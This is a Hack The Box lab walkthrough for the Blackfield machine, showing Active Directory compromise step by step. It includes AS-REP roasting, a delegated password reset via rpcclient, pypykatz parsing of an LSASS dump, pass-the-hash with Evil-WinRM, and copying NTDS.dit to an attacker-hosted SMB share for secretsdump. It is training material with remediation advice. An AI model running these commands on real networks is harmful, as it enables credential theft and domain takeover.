# Blackfield — Hack The Box Walkthrough

A walkthrough of the **Blackfield** machine on Hack The Box, covering Windows Active Directory reconnaissance, guest SMB enumeration, user discovery, AS-REP roasting, BloodHound analysis, delegated password-reset abuse, LSASS dump recovery, NTLM hash extraction, pass-the-hash access, Windows backup privileges, and domain credential extraction.

The initial Nmap scan identifies a Windows Active Directory environment for `blackfield.local`. Guest access to SMB exposes the `profiles$` and `forensic` shares. The profiles share contains a large number of user-named directories, which can be used to build a domain user list. The report then performs AS-REP roasting to identify accounts that do not require Kerberos pre-authentication and audits the returned hash offline.

BloodHound analysis identifies a delegated password-reset relationship: the `support` account can change the password of `audit`. The report uses the RPC password-change functionality to obtain the `audit` account context. Further SMB enumeration exposes forensic files, including an archive containing an LSASS dump. After extracting the archive, `pypykatz` is used to parse the dump and recover account credential material, including an NTLM hash. Pass-the-hash authentication with Evil-WinRM provides a shell as `svc_backup`.

The `svc_backup` account has the Windows `SeBackupPrivilege` right and belongs to the Backup Operators group. The report uses the backup-related files and the instructions found in `notes.txt` to access the domain controller's registry hives through an SMB share hosted from a Windows machine. The downloaded hive files are processed with Impacket `secretsdump` to extract domain hashes. The Administrator hash is then used for pass-the-hash authentication and root flag retrieval.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable Hack The Box lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, usernames, credentials, hashes, and flags are lab-specific. The original screenshots may contain sensitive lab credentials or hashes; those values are not repeated in this README.

## Machine Information

| Property | Details |
|---|---|
| Platform | Hack The Box |
| Machine | Blackfield |
| Difficulty | Hard |
| Operating System | Windows Server |
| Domain | `blackfield.local` |
| Target IP in report | `10.129.115.36` (HTB instance IP; changes per session) |
| Primary Services | DNS, HTTP, Kerberos, RPC, SMB, LDAP, WinRM |
| Initial Access Vector | Guest SMB access and user enumeration |
| Kerberos Attack | AS-REP roasting |
| Account Escalation | Support → Audit password reset |
| Credential Discovery | LSASS dump analysis with pypykatz |
| Intermediate Access | `svc_backup` via pass-the-hash |
| Privilege | `SeBackupPrivilege` / Backup Operators |
| Domain Credential Extraction | Registry hive backup + Impacket secretsdump |
| Final Access | Administrator via pass-the-hash |

## Scope

The assessment covers network service discovery, anonymous/guest SMB enumeration, user-directory discovery, AS-REP roasting, offline password auditing, BloodHound relationship analysis, delegated password-reset permissions, RPC password changes, forensic share enumeration, LSASS dump extraction, credential parsing, NTLM pass-the-hash authentication, Windows backup privilege enumeration, registry hive acquisition, domain hash extraction, and final administrative access.

## Objectives

- Identify exposed services and the Active Directory domain.
- Enumerate SMB shares using guest access.
- Discover user accounts from the `profiles$` share.
- Identify AS-REP roastable accounts and audit the returned hash.
- Collect and analyse Active Directory relationships with BloodHound.
- Identify the `support` to `audit` password-reset relationship.
- Change the `audit` account password through RPC in the lab.
- Enumerate accessible SMB and forensic resources.
- Retrieve and extract the LSASS dump archive.
- Parse LSASS data with `pypykatz`.
- Recover the `svc_backup` NTLM hash.
- Establish a WinRM session using pass-the-hash.
- Confirm Backup Operators membership and `SeBackupPrivilege`.
- Review `notes.txt` for the backup procedure.
- Use a Windows SMB share to transfer the registry hive files.
- Extract domain credential hashes with Impacket `secretsdump`.
- Authenticate as Administrator using pass-the-hash.
- Retrieve the user and root flags.

## Skills & Tools

`Nmap` · `SMBMap` · `smbclient` · `Kerberos` · `GetNPUsers.py` · `AS-REP Roasting` · `John the Ripper` · `BloodHound` · `rpcclient` · `Impacket` · `pypykatz` · `LSASS` · `NTLM` · `Evil-WinRM` · `SeBackupPrivilege` · `Backup Operators` · `reg.exe` · `SMB Server` · `secretsdump.py` · `Pass-the-Hash`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Guest SMB enumeration
        |
        v
profiles$ and forensic shares
        |
        v
Enumerate user profile directories
        |
        v
Build domain user list
        |
        v
AS-REP roasting
        |
        v
Offline hash audit
        |
        v
BloodHound relationship analysis
        |
        v
support --ForceChangePassword--> audit
        |
        v
Change audit password through RPC
        |
        v
Forensic SMB enumeration
        |
        v
Retrieve LSASS dump archive
        |
        v
Extract archive and parse dump with pypykatz
        |
        v
Recover svc_backup NTLM hash
        |
        v
Evil-WinRM pass-the-hash as svc_backup
        |
        v
SeBackupPrivilege / Backup Operators
        |
        v
Review backup instructions in notes.txt
        |
        v
Transfer registry hives through Windows SMB share
        |
        v
Impacket secretsdump
        |
        v
Recover Administrator NTLM hash
        |
        v
Evil-WinRM pass-the-hash as Administrator
        |
        v
Retrieve root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -p- -T4 -A <TARGET_IP>
```

The scan identifies a Windows Active Directory host. The domain context used throughout the report is `blackfield.local`. The exposed services include DNS, HTTP, Kerberos, RPC, SMB, LDAP, and WinRM.

![Blackfield walkthrough evidence 01 — Nmap scan](assets/blackfield-stage-01.png)

## SMB Enumeration and User Discovery

### 2. Enumerate SMB Shares as Guest

Use SMBMap to check guest access and enumerate available shares:

```bash
smbmap -H <TARGET_IP> -u 'guest' -p ''
```

The report confirms that guest access is available and identifies two accessible shares. The `profiles$` share contains user-related directories, while the `forensic` share provides the next area for investigation.

![Blackfield walkthrough evidence 02 — Guest SMB share enumeration](assets/blackfield-stage-02.png)

### 3. Browse the Accessible Shares

Connect to the `profiles$` share:

```bash
smbclient //<TARGET_IP>/profiles$ -N
```

List the contents:

```text
ls
```

The share contains a large collection of directories named after domain users. The report notes that there are more than 300 entries, providing a useful source for account-name enumeration.

![Blackfield walkthrough evidence 03 — Guest access to user profile directories](assets/blackfield-stage-03.png)

### 4. Enumerate the User Directories

List the directory names and save the output for processing. The goal is to build a clean candidate username list for subsequent Active Directory enumeration.

The report exports the directory listing and reviews the returned names. Keep the output as a text file so that it can be filtered and reused by the Kerberos enumeration tools.

![Blackfield walkthrough evidence 04 — Profile directory listing](assets/blackfield-stage-04.png)

### 5. Extract and Filter Usernames

Use command-line text processing to extract the account names from the directory listing:

```bash
cat profiles.txt | awk '{print $1}' > users.txt
```

Review and clean the resulting list before using it in Kerberos enumeration. Remove directory metadata, blank lines, and any non-user entries.

![Blackfield walkthrough evidence 05 — User list extraction](assets/blackfield-stage-05.png)

### 6. Prepare the Candidate Account List

The report refines the extracted names into a list suitable for the next stage. This provides the usernames needed to test for accounts that have Kerberos pre-authentication disabled.

```bash
sort -u users.txt -o users.txt
```

![Blackfield walkthrough evidence 06 — Prepared username list](assets/blackfield-stage-06.png)

## AS-REP Roasting

### 7. Enumerate Accounts Without Kerberos Pre-Authentication

Use Impacket `GetNPUsers.py` to check the candidate accounts for AS-REP roastable configurations:

```bash
impacket-GetNPUsers blackfield.local/ \
  -usersfile users.txt \
  -dc-ip <TARGET_IP> \
  -format hashcat \
  -outputfile asrep_hashes.txt
```

Accounts configured with the `DONT_REQ_PREAUTH` setting can return AS-REP material without the normal pre-authentication exchange. The report identifies an account that returns a roastable hash.

![Blackfield walkthrough evidence 07 — AS-REP roasting enumeration](assets/blackfield-stage-07.png)

### 8. Audit the AS-REP Hash Offline

Use John the Ripper to audit the returned hash:

```bash
john asrep_hashes.txt --wordlist=<WORDLIST_PATH>
```

The report successfully recovers the password for the identified account. Do not publish the recovered password; use a placeholder in public documentation and keep lab secrets in private notes.

![Blackfield walkthrough evidence 08 — AS-REP hash cracking](assets/blackfield-stage-08.png)

## BloodHound and Delegated Password Reset

### 9. Enumerate Active Directory Relationships

After the initial account discovery, collect domain information for BloodHound analysis. The report uses BloodHound to identify delegated rights and potential paths between user accounts.

Review the graph for password-reset permissions and other account-control relationships. The key finding is that the `support` account can change the password of the `audit` account.

![Blackfield walkthrough evidence 09 — BloodHound relationship enumeration](assets/blackfield-stage-09.png)

### 10. Review the ForceChangePassword Permission

BloodHound identifies the following relationship:

```text
support --ForceChangePassword--> audit
```

This permission allows the principal on the left to reset the target account's password without knowing the target's existing password. The report uses this delegated permission to obtain the `audit` account context.

![Blackfield walkthrough evidence 10 — ForceChangePassword relationship details](assets/blackfield-stage-10.png)

### 11. Confirm the Relationship in BloodHound

The graph view shows the relationship between `support` and `audit`. This is the basis for the next password-reset operation.

![Blackfield walkthrough evidence 11 — BloodHound account-control graph](assets/blackfield-stage-11.png)

### 12. Change the Audit Password Through RPC

Use `rpcclient` with the authorised `support` account and the lab credentials:

```bash
rpcclient -U 'blackfield.local/support%<SUPPORT_PASSWORD>' <TARGET_IP>
```

At the RPC prompt, use the password-setting operation:

```text
setuserinfo2 audit 23 <NEW_AUDIT_PASSWORD>
```

The report confirms that the delegated permission allows the password change. Use a unique lab-only password and do not reuse it elsewhere.

![Blackfield walkthrough evidence 12 — RPC password change](assets/blackfield-stage-12.png)

## Forensic Share and LSASS Dump

### 13. Check Access with the Audit Account

Validate the new `audit` credentials against SMB:

```bash
smbmap -H <TARGET_IP> -u 'audit' -p '<NEW_AUDIT_PASSWORD>'
```

The report uses the account to continue enumerating available resources and identifies accessible forensic material.

![Blackfield walkthrough evidence 13 — SMB enumeration as audit](assets/blackfield-stage-13.png)

### 14. Enumerate the Forensic Share

Connect to the forensic share and inspect its contents:

```bash
smbclient //<TARGET_IP>/forensic -U 'audit'
```

List the available files:

```text
ls
```

The report identifies files related to Windows memory or credential analysis, including an archive containing an LSASS dump. LSASS process memory can contain credential material, so access to these files represents a significant security exposure.

![Blackfield walkthrough evidence 14 — Forensic share enumeration](assets/blackfield-stage-14.png)

### 15. Retrieve and Extract the Archive

Download the relevant archive from the share:

```text
get <LSASS_ARCHIVE>
```

Extract it locally:

```bash
unzip <LSASS_ARCHIVE>
```

The report shows the extracted dump file and supporting forensic artifacts. Treat the dump as highly sensitive because it may contain password-derived material and authentication secrets.

![Blackfield walkthrough evidence 15 — Downloaded forensic archive](assets/blackfield-stage-15.png)

### 16. Review the Extracted Files

Inspect the extracted directory and identify the LSASS dump file. The report confirms that the archive contains the memory dump required for offline analysis.

```bash
ls -lah
```

![Blackfield walkthrough evidence 16 — Extracted LSASS dump files](assets/blackfield-stage-16.png)

### 17. Parse the LSASS Dump with pypykatz

Use `pypykatz` to parse the dump:

```bash
pypykatz lsa minidump <LSASS_DUMP_FILE>
```

The tool extracts credential-related structures from the memory image. The report identifies account information and NTLM hash material associated with the `svc_backup` account.

Do not publish the recovered hash or any plaintext credentials. The extracted values are authentication secrets and should remain private.

![Blackfield walkthrough evidence 17 — pypykatz LSASS analysis](assets/blackfield-stage-17.png)

## Initial Shell and User Flag

### 18. Authenticate as svc_backup with Pass-the-Hash

Use the recovered NTLM hash to establish an Evil-WinRM session:

```bash
evil-winrm -i <TARGET_IP> \
  -u 'svc_backup' \
  -H '<SVC_BACKUP_NTLM_HASH>'
```

Verify the current identity:

```powershell
whoami
```

The report confirms a session as the `svc_backup` account.

![Blackfield walkthrough evidence 18 — User flag and svc_backup session evidence](assets/blackfield-stage-18.png)

### 19. Confirm Backup Privileges

Enumerate the account's group memberships and privileges:

```powershell
whoami /all
```

The report identifies membership in the Backup Operators group and the `SeBackupPrivilege` privilege. This right can permit backup operations that bypass normal file-system access checks when used through the appropriate backup APIs and procedures.

![Blackfield walkthrough evidence 19 — Backup Operators and SeBackupPrivilege](assets/blackfield-stage-19.png)

### 20. Review the Backup Notes

Inspect the user's Desktop and relevant notes:

```powershell
cd C:\Users\svc_backup\Desktop
dir
type notes.txt
```

The report finds instructions describing the backup procedure and the need to use a Windows SMB share for transferring the files. This is important because the workflow relies on Windows backup semantics and the expected file-copy behavior.

![Blackfield walkthrough evidence 20 — Backup notes and file enumeration](assets/blackfield-stage-20.png)

### 21. Review notes.txt

The note explains the backup process and provides context for the registry hive collection. The report uses this information to prepare a Windows-hosted SMB destination rather than relying on a Linux SMB server for the required workflow.

![Blackfield walkthrough evidence 21 — Backup procedure notes](assets/blackfield-stage-21.png)

## Registry Hive Backup and Domain Hash Extraction

### 22. Start an SMB Share on a Windows Machine

The report uses a Windows machine to host the SMB share. Create a directory for the transferred files and share it with the required access permissions.

The screenshot records the Windows SMB share setup. Keep the share restricted to the lab network and remove it after the assessment.

![Blackfield walkthrough evidence 22 — Windows SMB share setup](assets/blackfield-stage-22.png)

### 23. Connect to the SMB Share from the Target

From the `svc_backup` WinRM session, connect to the Windows SMB share using `net use`:

```cmd
net use \\<ATTACKER_IP>\<SHARE_NAME> /user:<SHARE_USER> <SHARE_PASSWORD>
```

The report confirms that the connection succeeds. This provides a destination for the backup files collected from the domain controller.

![Blackfield walkthrough evidence 23 — Connect to the Windows SMB share](assets/blackfield-stage-23.png)

### 24. Back Up the Registry Hives

Use the backup procedure documented in the lab notes to collect the required registry hives and save them to the connected SMB share. The key files used for offline credential extraction are:

- `SYSTEM`
- `NTDS.dit`

The report shows the file-transfer and backup output. These files contain highly sensitive domain credential material and should never be exposed in a public repository.

![Blackfield walkthrough evidence 24 — Registry and directory database backup](assets/blackfield-stage-24.png)

### 25. Confirm the Backup Files

Verify that the hive and database files have arrived in the Windows SMB share. The report confirms successful file creation and transfer.

Keep the files in a protected lab directory and delete them after completing the exercise.

![Blackfield walkthrough evidence 25 — Backup file transfer confirmation](assets/blackfield-stage-25.png)

### 26. Extract Domain Credentials with Impacket secretsdump

Use Impacket `secretsdump` with the collected SYSTEM hive and Active Directory database:

```bash
impacket-secretsdump \
  -ntds <NTDS_FILE> \
  -system <SYSTEM_HIVE> \
  LOCAL
```

The tool extracts domain account credential material from the offline files. The report identifies the Administrator NTLM hash, which is used for the final authentication step.

![Blackfield walkthrough evidence 26 — Impacket secretsdump command](assets/blackfield-stage-26.png)

### 27. Review the Extracted Domain Hashes

The output contains domain account hashes, including the Administrator account. The hash is intentionally omitted from this README because it is reusable authentication material.

![Blackfield walkthrough evidence 27 — Extracted domain credential hashes](assets/blackfield-stage-27.png)

## Administrator Access

### 28. Authenticate as Administrator with Pass-the-Hash

Use Evil-WinRM with the recovered Administrator NTLM hash:

```bash
evil-winrm -i <TARGET_IP> \
  -u 'Administrator' \
  -H '<ADMINISTRATOR_NTLM_HASH>'
```

Verify the account context:

```powershell
whoami
```

The report confirms administrative access and completes the privilege-escalation path.

![Blackfield walkthrough evidence 28 — Final Administrator pass-the-hash access](assets/blackfield-stage-28.png)

### 29. Retrieve the Root Flag

Once authenticated as Administrator, navigate to the Administrator Desktop and retrieve the root flag:

```powershell
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

The final evidence confirms successful administrative access. The flag value is not repeated in this README.

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Guest access to SMB shares | High | Exposes user profile information and forensic resources |
| Large user directory listing in `profiles$` | Medium | Enables account-name discovery and targeted enumeration |
| AS-REP roastable account | High | Allows offline password auditing without normal pre-authentication |
| `support` has ForceChangePassword over `audit` | High | Allows unauthorised password reset of another domain account |
| LSASS dump accessible through forensic share | Critical | Exposes credential material and NTLM hashes |
| `svc_backup` has Backup Operators membership and SeBackupPrivilege | High | Allows sensitive file backup operations and access to protected data |
| Registry hive and NTDS database exposure | Critical | Enables offline extraction of domain password hashes |
| Administrator NTLM hash recovered | Critical | Enables privileged pass-the-hash authentication |
| Administrator access obtained | Critical | Demonstrates full compromise of the host |

## Remediation Recommendations

- Disable guest access to SMB shares unless there is a documented business requirement.
- Restrict `profiles$` and forensic share permissions to authorised users.
- Avoid exposing large user inventories through unauthenticated or guest-readable shares.
- Require Kerberos pre-authentication for all user accounts unless a documented exception exists.
- Monitor for AS-REP roasting activity and audit accounts with `DONT_REQ_PREAUTH`.
- Remove unnecessary ForceChangePassword and other delegated ACL permissions.
- Restrict password-reset rights to approved identity-management roles.
- Protect LSASS memory and prevent unprivileged access to memory dumps.
- Restrict forensic dump files and archives using strong access controls and encryption.
- Rotate credentials for any accounts whose secrets may have appeared in LSASS dumps.
- Limit Backup Operators membership and review all assignments of `SeBackupPrivilege`.
- Monitor backup operations and access to sensitive registry hives and `NTDS.dit`.
- Restrict SMB access to approved hosts and use network segmentation.
- Protect registry hive backups and domain database exports as highly sensitive data.
- Monitor for suspicious use of `secretsdump`, remote registry access, and pass-the-hash authentication.
- Use privileged access workstations and dedicated administrative accounts.
- Rotate privileged credentials and invalidate exposed NTLM hashes after a compromise.

## References

- [Hack The Box — Blackfield](https://www.hackthebox.com/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [SMBMap](https://github.com/ShawnDEvans/smbmap)
- [Impacket](https://github.com/fortra/impacket)
- [BloodHound](https://github.com/SpecterOps/BloodHound)
- [John the Ripper](https://www.openwall.com/john/)
- [pypykatz](https://github.com/skelsec/pypykatz)
- [Evil-WinRM](https://github.com/Hackplayers/evil-winrm)
- [MITRE ATT&CK — AS-REP Roasting](https://attack.mitre.org/techniques/T1558/004/)
- [MITRE ATT&CK — OS Credential Dumping: LSASS Memory](https://attack.mitre.org/techniques/T1003/001/)
- [MITRE ATT&CK — OS Credential Dumping: NTDS](https://attack.mitre.org/techniques/T1003/003/)
- [MITRE ATT&CK — Pass the Hash](https://attack.mitre.org/techniques/T1550/002/)

---

*All 28 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap scan; SMBMap guest enumeration; guest share access; user profile directory listing; username extraction; prepared user list; AS-REP enumeration; AS-REP hash audit; BloodHound enumeration; ForceChangePassword help/details; BloodHound relationship graph; RPC password change; SMB access validation; forensic share enumeration; archive retrieval; extracted dump files; pypykatz LSASS analysis; svc_backup user evidence; Backup Operators and SeBackupPrivilege; backup file enumeration; notes.txt; Windows SMB share setup; net use connection; registry and database backup; backup transfer confirmation; secretsdump invocation; extracted domain hashes; and final Administrator pass-the-hash access. The original screenshots may contain lab secrets; this README uses placeholders and does not reproduce passwords or hashes. The target address is specific to the source report and must be replaced with the IP assigned to the current HTB instance.*
